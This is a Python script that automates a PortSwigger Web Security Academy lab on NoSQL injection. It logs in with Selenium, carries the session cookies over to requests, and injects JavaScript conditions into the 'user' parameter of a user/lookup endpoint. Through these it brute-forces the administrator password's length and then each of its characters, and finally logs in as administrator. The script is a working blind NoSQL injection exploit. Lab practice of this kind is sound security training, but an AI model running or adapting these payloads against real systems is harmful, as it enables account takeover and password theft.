# /// script
# requires-python = ">=3.12"
# dependencies = [
#     "requests",
#     "python-dotenv",
#     "selenium",
# ]
# ///

import os, requests, string, json
from dotenv import load_dotenv
from selenium import webdriver
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.by import By

load_dotenv()

COOKIE_FILE = "cookies.json"
BASE_DOMAIN = "https://portswigger.net"
ACCOUNT_URL = "https://portswigger.net/users/youraccount"
LAB_GENERATOR_LINK = "https://portswigger.net/academy/labs/launch/4a6884ba4c15a8785848b9e6bd721f6e7086c5ddfa9e3acce8d35f44effbca30?referrer=%2fweb-security%2fnosql-injection%2flab-nosql-injection-extract-data"

XPATHS = {
    "portswigger": {
        "username": "//*[@id='username']",
        "password": "//*[@id='password']",
        "form": "/html/body/div/main/section/div/div/div/form"
    },
    "lab": {
        "username": "/html/body/div[2]/section/div/section/form/input[2]",
        "password": "/html/body/div[2]/section/div/section/form/input[3]",
        "form": "/html/body/div[2]/section/div/section/form"
    } 
}


def xpath_login(d,user_xpath, password_xpath, form_xpath, username, password):
    form = WebDriverWait(d, 5).until(EC.presence_of_element_located((By.XPATH, form_xpath)))
    username_field = d.find_element(By.XPATH, user_xpath)
    password_field = d.find_element(By.XPATH, password_xpath)
    
    username_field.send_keys(username)
    password_field.send_keys(password)
    form.submit()
    while d.find_elements(By.XPATH, form_xpath):
        pass


def load_cookies(d,page,cookie_file):
    if os.path.exists(cookie_file):
        try:
            with open(cookie_file, "r") as file:
                cookies = json.load(file)
        except (json.JSONDecodeError, FileNotFoundError):
            cookies = []

        if cookies:
            d.get(page)

            for cookie in cookies:
                if cookie.get("expiry") is None:
                    cookie.pop("expiry", None)
                try:
                    d.add_cookie(cookie)
                except Exception as e:
                    print(e)
                
    else:
        print("Cookie file does not exist")


def login(driver, lab_session):
    load_cookies(driver, BASE_DOMAIN,COOKIE_FILE)

    # PortSwigger Login
    driver.get(ACCOUNT_URL)
    if "login" in driver.current_url.lower():
        print("Not authenticated")

        xpath_login(driver,
            XPATHS["portswigger"]["username"],
            XPATHS["portswigger"]["password"],
            XPATHS["portswigger"]["form"],
            os.getenv("portswigger_username", ""),
            os.getenv("portswigger_password", "")
        )
        ## Saving Selenium PortSwigger Cookies for later
        with open(COOKIE_FILE, "w") as file:
            json.dump(driver.get_cookies(),file)
    
    # Lab Login
    driver.get(LAB_GENERATOR_LINK)
    lab_url = driver.current_url
    driver.get(lab_url+"login")
    
    xpath_login(driver,
        XPATHS["lab"]["username"],
        XPATHS["lab"]["password"],
        XPATHS["lab"]["form"],
        os.getenv("lab_username", ""),
        os.getenv("lab_password", "")
    )

    ## Extracting the session cookies to manage the rest of the lab with requests.
    for c in driver.get_cookies():
        lab_session.cookies.set(
        c["name"],
        c["value"],
        domain=c["domain"],
        path=c["path"],
        secure=c["secure"],
        expires=c.get("expiry")
        )

    return lab_url


def get_password(session, endpoint):
    characters = (
        string.ascii_letters
        + string.digits
        + string.punctuation
        + " "
    )

    target_response = {
        "username": "administrator",
        "email": "admin@normal-user.net",
        "role": "administrator"
    }
    
    ## Finding password length
    print(f"\n{'-'*60}\n Fuzzing password length \n{'-'*60}")
    pass_length = 0
    for i in range(30,0,-1):
        payload = {
                "user": f"administrator' && this.password.length < {i} || 'a'=='b"
            }
        page = session.get(endpoint,payload)
        if page.json() != target_response:
            print(f"\n{'='*60}\n The password length is: {i} \n{'='*60}")
            pass_length = i
            break
        
    ## Finding password
    print(f"\n{'-'*60}\n Fuzzing characters, finding passsword \n{'-'*60}")
    password = []
    for i in range(pass_length):
        for char in characters:
            payload = {
                            "user": f"administrator' && this.password[{i}]=='{char}"
                        }
            page = session.get(endpoint,payload)
            if page.json() == target_response:
                password.append(char) 
                break
    password = "".join(password)
    
    print(f"\n{'='*60}\n {password} \n{'='*60}\n")

    return password

    
def main():
    # Creating selenium driver and requests session
    with webdriver.Chrome() as driver, requests.Session() as lab_session:
        driver.minimize_window()

        # Login and getting lab url
        lab_url = login(driver, lab_session)

        # Endpoint to attack
        endpoint = lab_url + "user/lookup"

        # Getting the password
        password = get_password(lab_session, endpoint)

        # Final login
        driver.maximize_window()
        driver.get(lab_url + "login")

        xpath_login(driver,
            XPATHS["lab"]["username"],
            XPATHS["lab"]["password"],
            XPATHS["lab"]["form"],
            "administrator",
            password
        )

        input("\n\n Press a key to close \n\n")


if __name__ == "__main__":
    main()
